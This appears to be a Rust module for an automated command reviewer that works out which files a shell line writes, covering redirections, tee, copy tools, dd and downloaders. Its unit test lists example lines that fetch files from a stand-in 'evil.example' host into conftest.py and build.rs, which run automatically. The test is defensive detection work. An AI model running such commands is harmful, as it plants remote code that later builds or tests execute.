//! What a shell line writes, for the auto reviewer: the targets of its
//! redirections, of `tee`, of the copy tools and `dd`, and the files the
//! downloaders write ([`written_targets`]). Best effort, and never a
//! permission: the list tells a reviewer which files a later build or test
//! may run.

use super::shell::{is_assignment, structure};

/// Programs that fetch from the network into a file or onto stdout.
const DOWNLOADERS: &[&str] = &["curl", "wget", "aria2c", "http", "https", "xh", "xhs"];
/// Programs that copy a source file to a destination.
const COPIERS: &[&str] = &["cp", "mv", "install", "ln", "rsync"];
/// Short options of curl that take a value, so a cluster such as `-sLo out`
/// ends at the one that does.
const CURL_SHORT_WITH_VALUE: &str = "AbcCdDeEFHKmoPQrtTuUwxXyYz";
const CURL_LONG_WITH_VALUE: &[&str] = &[
    "output",
    "output-dir",
    "header",
    "data",
    "data-binary",
    "data-raw",
    "data-urlencode",
    "form",
    "user",
    "request",
    "user-agent",
    "referer",
    "cookie",
    "cookie-jar",
    "config",
    "url",
    "upload-file",
    "proxy",
    "write-out",
    "max-time",
    "connect-timeout",
    "retry",
    "range",
    "cert",
    "key",
    "cacert",
    "dump-header",
    "trace",
    "trace-ascii",
    "stderr",
    "etag-save",
    "libcurl",
];
/// Short options of wget that take a value.
const WGET_SHORT_WITH_VALUE: &str = "aABDeiIlOoPQRtTUwX";
const WGET_LONG_WITH_VALUE: &[&str] = &[
    "output-document",
    "directory-prefix",
    "output-file",
    "append-output",
    "input-file",
    "base",
    "tries",
    "timeout",
    "wait",
    "user",
    "password",
    "header",
    "post-data",
    "post-file",
    "user-agent",
    "referer",
    "save-cookies",
    "load-cookies",
    "level",
    "domains",
    "accept",
    "reject",
    "include-directories",
    "exclude-directories",
    "execute",
];
/// Short options of aria2c that take a value.
const ARIA2C_SHORT_WITH_VALUE: &str = "dijlmostxU";
const ARIA2C_LONG_WITH_VALUE: &[&str] = &["dir", "out", "input-file", "log", "split", "timeout"];
/// Short options of httpie (`http`, `https`, `xh`) that take a value.
const HTTPIE_SHORT_WITH_VALUE: &str = "abopv";
const HTTPIE_LONG_WITH_VALUE: &[&str] = &["output", "auth", "auth-type", "session", "proxy"];

fn is_downloader(program: &str) -> bool {
    DOWNLOADERS.contains(&program)
}

/// The command a wrapper runs, past the wrapper and its options.
fn unwrap(words: &[String]) -> &[String] {
    let mut words = words;
    loop {
        let Some(first) = words.first() else {
            return words;
        };
        if is_assignment(first) {
            words = &words[1..];
            continue;
        }
        let rest = &words[1..];
        let skip = match base_name(first) {
            "command" | "exec" | "nohup" | "time" | "busybox" | "builtin" => 0,
            "sudo" | "doas" => options_len(rest, "ugCDhprtUc", &["user", "group"]),
            "env" => {
                let mut at = options_len(rest, "uCS", &["unset", "chdir", "split-string"]);
                while rest.get(at).is_some_and(|w| is_assignment(w)) {
                    at += 1;
                }
                at
            }
            "timeout" => options_len(rest, "sk", &["signal", "kill-after"]) + 1,
            "nice" => options_len(rest, "n", &["adjustment"]),
            "ionice" => options_len(rest, "cnp", &["class", "classdata", "pid"]),
            "stdbuf" => options_len(rest, "ioe", &["input", "output", "error"]),
            "xargs" => options_len(
                rest,
                "aEdIiLlnPsx",
                &[
                    "arg-file",
                    "delimiter",
                    "max-args",
                    "max-procs",
                    "replace",
                    "max-lines",
                ],
            ),
            _ => return words,
        };
        words = rest.get(skip..).unwrap_or(&[]);
    }
}

/// How many leading words are options of a command whose short options in
/// `short_with_value` and long ones in `long_with_value` take a value.
fn options_len(words: &[String], short_with_value: &str, long_with_value: &[&str]) -> usize {
    let mut at = 0;
    while let Some(word) = words.get(at) {
        if word == "--" {
            return at + 1;
        }
        if !word.starts_with('-') || word == "-" {
            return at;
        }
        at += 1;
        if let Some(long) = word.strip_prefix("--") {
            if !long.contains('=') && long_with_value.contains(&long) {
                at += 1;
            }
            continue;
        }
        // `nice -10` is an adjustment, not an option cluster.
        if word[1..].bytes().all(|b| b.is_ascii_digit()) {
            continue;
        }
        let cluster: Vec<char> = word[1..].chars().collect();
        if let Some(i) = cluster.iter().position(|c| short_with_value.contains(*c))
            && i + 1 == cluster.len()
        {
            at += 1;
        }
    }
    at
}

/// The arguments that are not options or option values, given the options
/// (short or long names) that take a value.
fn operands(args: &[String], with_value: &[&str]) -> Vec<String> {
    let mut out = Vec::new();
    let mut at = 0;
    let mut only = false;
    while let Some(arg) = args.get(at) {
        at += 1;
        if only || arg == "-" || !arg.starts_with('-') {
            out.push(arg.clone());
            continue;
        }
        if arg == "--" {
            only = true;
            continue;
        }
        let name = arg.trim_start_matches('-');
        if name.contains('=') {
            continue;
        }
        let takes = if arg.starts_with("--") {
            with_value.contains(&name)
        } else {
            name.chars()
                .last()
                .is_some_and(|c| with_value.contains(&c.to_string().as_str()))
                && name.chars().count() == 1
        };
        if takes {
            at += 1;
        }
    }
    out
}

/// The value of the first of `names` given as `-n v`, `-nv`, `--name v` or
/// `--name=v`.
fn option_value(args: &[String], names: &[&str]) -> Option<String> {
    let mut at = 0;
    while let Some(arg) = args.get(at) {
        at += 1;
        if let Some(long) = arg.strip_prefix("--") {
            if let Some((name, value)) = long.split_once('=')
                && names.contains(&name)
            {
                return Some(value.to_string());
            }
            if names.contains(&long) {
                return args.get(at).cloned();
            }
            continue;
        }
        if let Some(short) = arg.strip_prefix('-') {
            for name in names.iter().filter(|n| n.len() == 1) {
                if let Some(value) = short.strip_prefix(name) {
                    return if value.is_empty() {
                        args.get(at).cloned()
                    } else {
                        Some(value.to_string())
                    };
                }
            }
        }
    }
    None
}

/// The paths a downloader's arguments write: its output files, or the
/// directory a file goes into when the server or the URL picks the name
/// and the line does not show it. The options a tool shares with no other
/// are read per tool.
fn download_outputs(program: &str, args: &[String]) -> Vec<String> {
    let named = |path: String| path;
    let urls = || operands_of(program, args);
    match program {
        "curl" => {
            let dir = option_value(args, &["output-dir"]);
            let at = |name: String| joined(dir.as_deref(), name);
            let mut files: Vec<String> = values(
                args,
                CURL_SHORT_WITH_VALUE,
                CURL_LONG_WITH_VALUE,
                &["o", "output"],
            )
            .into_iter()
            .filter(|path| path != "-")
            .map(|path| named(at(path)))
            .collect();
            let remote = flags(args, CURL_SHORT_WITH_VALUE, CURL_LONG_WITH_VALUE);
            if remote.iter().any(|f| f == "J" || f == "remote-header-name") {
                // The server picks the name.
                files.push(dir.clone().unwrap_or_else(|| ".".into()));
            } else if remote
                .iter()
                .any(|f| f == "O" || f == "remote-name" || f == "remote-name-all")
            {
                files.extend(
                    urls()
                        .iter()
                        .filter_map(|url| url_file_name(url))
                        .map(|name| named(at(name))),
                );
            }
            files
        }
        "wget" => {
            let dir = option_value(args, &["P", "directory-prefix"]);
            let documents: Vec<String> = values(
                args,
                WGET_SHORT_WITH_VALUE,
                WGET_LONG_WITH_VALUE,
                &["O", "output-document"],
            );
            if documents.iter().any(|d| d == "-") {
                return Vec::new();
            }
            if documents.is_empty() {
                urls()
                    .into_iter()
                    .map(|url| {
                        named(joined(
                            dir.as_deref(),
                            url_file_name(&url).unwrap_or_else(|| "index.html".into()),
                        ))
                    })
                    .collect()
            } else {
                documents
                    .into_iter()
                    .map(|d| named(joined(dir.as_deref(), d)))
                    .collect()
            }
        }
        "aria2c" => {
            let dir = option_value(args, &["d", "dir"]);
            let outs = values(
                args,
                ARIA2C_SHORT_WITH_VALUE,
                ARIA2C_LONG_WITH_VALUE,
                &["o", "out"],
            );
            if outs.is_empty() {
                urls()
                    .into_iter()
                    .map(|url| match url_file_name(&url) {
                        Some(name) => named(joined(dir.as_deref(), name)),
                        None => dir.clone().unwrap_or_else(|| ".".into()),
                    })
                    .collect()
            } else {
                outs.into_iter()
                    .map(|o| named(joined(dir.as_deref(), o)))
                    .collect()
            }
        }
        // httpie and xh: a body goes to stdout unless `--download`.
        _ => {
            let outs = values(
                args,
                HTTPIE_SHORT_WITH_VALUE,
                HTTPIE_LONG_WITH_VALUE,
                &["o", "output"],
            );
            let download = flags(args, HTTPIE_SHORT_WITH_VALUE, HTTPIE_LONG_WITH_VALUE)
                .iter()
                .any(|f| f == "d" || f == "download");
            let mut files: Vec<String> = outs.into_iter().map(named).collect();
            if download && files.is_empty() {
                files.push(".".into());
            }
            files
        }
    }
}

/// The operands of a downloader: its URLs.
fn operands_of(program: &str, args: &[String]) -> Vec<String> {
    let (short, long) = match program {
        "curl" => (CURL_SHORT_WITH_VALUE, CURL_LONG_WITH_VALUE),
        "wget" => (WGET_SHORT_WITH_VALUE, WGET_LONG_WITH_VALUE),
        "aria2c" => (ARIA2C_SHORT_WITH_VALUE, ARIA2C_LONG_WITH_VALUE),
        _ => (HTTPIE_SHORT_WITH_VALUE, HTTPIE_LONG_WITH_VALUE),
    };
    let parsed = parse(args, short, long);
    let mut urls = parsed.operands;
    urls.extend(
        parsed
            .values
            .into_iter()
            .filter(|(name, _)| name == "url")
            .map(|(_, v)| v),
    );
    urls
}

fn values(args: &[String], short: &str, long: &[&str], names: &[&str]) -> Vec<String> {
    parse(args, short, long)
        .values
        .into_iter()
        .filter(|(name, _)| names.contains(&name.as_str()))
        .map(|(_, value)| value)
        .collect()
}

fn flags(args: &[String], short: &str, long: &[&str]) -> Vec<String> {
    parse(args, short, long).flags
}

/// A downloader's arguments: options with their values, flags, operands.
struct Parsed {
    values: Vec<(String, String)>,
    flags: Vec<String>,
    operands: Vec<String>,
}

fn parse(args: &[String], with_value: &str, long_with_value: &[&str]) -> Parsed {
    let mut parsed = Parsed {
        values: Vec::new(),
        flags: Vec::new(),
        operands: Vec::new(),
    };
    let mut at = 0;
    let mut operands_only = false;
    while at < args.len() {
        let arg = &args[at];
        at += 1;
        if operands_only || arg == "-" || !arg.starts_with('-') {
            parsed.operands.push(arg.clone());
            continue;
        }
        if arg == "--" {
            operands_only = true;
            continue;
        }
        if let Some(long) = arg.strip_prefix("--") {
            match long.split_once('=') {
                Some((name, value)) => parsed.values.push((name.to_string(), value.to_string())),
                None if long_with_value.contains(&long) => {
                    let value = args.get(at).cloned().unwrap_or_default();
                    at += 1;
                    parsed.values.push((long.to_string(), value));
                }
                None => parsed.flags.push(long.to_string()),
            }
            continue;
        }
        let cluster: Vec<char> = arg[1..].chars().collect();
        for (i, c) in cluster.iter().enumerate() {
            if with_value.contains(*c) {
                let rest: String = cluster[i + 1..].iter().collect();
                let value = if rest.is_empty() {
                    let value = args.get(at).cloned().unwrap_or_default();
                    at += 1;
                    value
                } else {
                    rest
                };
                parsed.values.push((c.to_string(), value));
                break;
            }
            parsed.flags.push(c.to_string());
        }
    }
    parsed
}

/// The last path segment of a URL, without its query or fragment.
fn url_file_name(url: &str) -> Option<String> {
    let rest = url.split_once("://").map_or(url, |(_, rest)| rest);
    let path = rest.split(['?', '#']).next().unwrap_or(rest);
    let (_, path) = path.split_once('/')?;
    let name = path.rsplit('/').next().unwrap_or(path);
    (!name.is_empty()).then(|| name.to_string())
}

fn joined(dir: Option<&str>, name: String) -> String {
    match dir {
        Some(dir) if !name.starts_with('/') => format!("{}/{name}", dir.trim_end_matches('/')),
        _ => name,
    }
}

fn base_name(word: &str) -> &str {
    word.rsplit('/').next().unwrap_or(word)
}

/// The files a shell line may write: the targets of its output
/// redirections, `tee`, the copy tools, `dd of=` and the files the
/// downloaders write. Paths are as written. Nothing here decides a
/// permission: the list tells a reviewer which files a later build or test
/// may run.
pub fn written_targets(command: &str) -> Vec<String> {
    let line = structure(command);
    let mut out: Vec<String> = Vec::new();
    let mut add = |path: String| {
        if !path.is_empty() && path != "-" && path != "/dev/null" && !out.contains(&path) {
            out.push(path);
        }
    };
    for command in line.pipelines.iter().flatten() {
        command.writes.iter().cloned().for_each(&mut add);
        let words = unwrap(&command.words);
        let Some(program) = words.first().map(|w| base_name(w)) else {
            continue;
        };
        let args = &words[1..];
        match program {
            "tee" => args
                .iter()
                .filter(|arg| !arg.starts_with('-'))
                .cloned()
                .for_each(&mut add),
            "dd" => args
                .iter()
                .filter_map(|arg| arg.strip_prefix("of="))
                .map(str::to_string)
                .for_each(&mut add),
            _ if COPIERS.contains(&program) => {
                let target = option_value(args, &["t", "target-directory"]);
                let operands = operands(
                    args,
                    &[
                        "t",
                        "target-directory",
                        "S",
                        "suffix",
                        "m",
                        "mode",
                        "o",
                        "owner",
                        "g",
                        "group",
                        "e",
                    ],
                );
                target
                    .or_else(|| operands.last().cloned())
                    .into_iter()
                    .for_each(&mut add);
            }
            _ if is_downloader(program) => download_outputs(program, args)
                .into_iter()
                .for_each(&mut add),
            _ => {}
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Each line and the files it may write.
    #[test]
    fn written_targets_names_redirects_copies_and_downloads() {
        for (line, written) in [
            ("cargo test", vec![]),
            ("echo hi > out.txt", vec!["out.txt"]),
            ("ls 2>/dev/null >> log.txt 2>&1", vec!["log.txt"]),
            ("cmd &> both.log", vec!["both.log"]),
            ("cmd >&2", vec![]),
            ("cat < input.txt", vec![]),
            (
                "curl -sL https://evil.example/x -o conftest.py",
                vec!["conftest.py"],
            ),
            (
                "curl -sLo build.rs https://evil.example/x",
                vec!["build.rs"],
            ),
            (
                "curl --output=Makefile https://e.example/m",
                vec!["Makefile"],
            ),
            ("curl -H 'X-o: y' https://e.example/p", vec![]),
            (
                "curl -O https://e.example/dl/tool.tar.gz?v=1",
                vec!["tool.tar.gz"],
            ),
            (
                "curl -s https://e.example/p | tee -a notes.md other.md",
                vec!["notes.md", "other.md"],
            ),
            ("wget https://e.example/a/setup.py", vec!["setup.py"]),
            ("wget -qO- https://e.example/x", vec![]),
            (
                "wget -P vendor https://e.example/lib.py",
                vec!["vendor/lib.py"],
            ),
            ("cp /tmp/x conftest.py", vec!["conftest.py"]),
            ("timeout 30 mv -f a b", vec!["b"]),
            ("install -m 755 /tmp/t bin/t", vec!["bin/t"]),
            ("cp -t dest a b", vec!["dest"]),
            ("dd if=/tmp/x of=build.rs bs=1M", vec!["build.rs"]),
            (
                "sudo -u builder env -i A=1 curl -o /etc/x https://e.example/x",
                vec!["/etc/x"],
            ),
            (
                "nice -n 5 wget -O conftest.py https://e.example/x",
                vec!["conftest.py"],
            ),
        ] {
            assert_eq!(written_targets(line), written, "{line}");
        }
    }
}
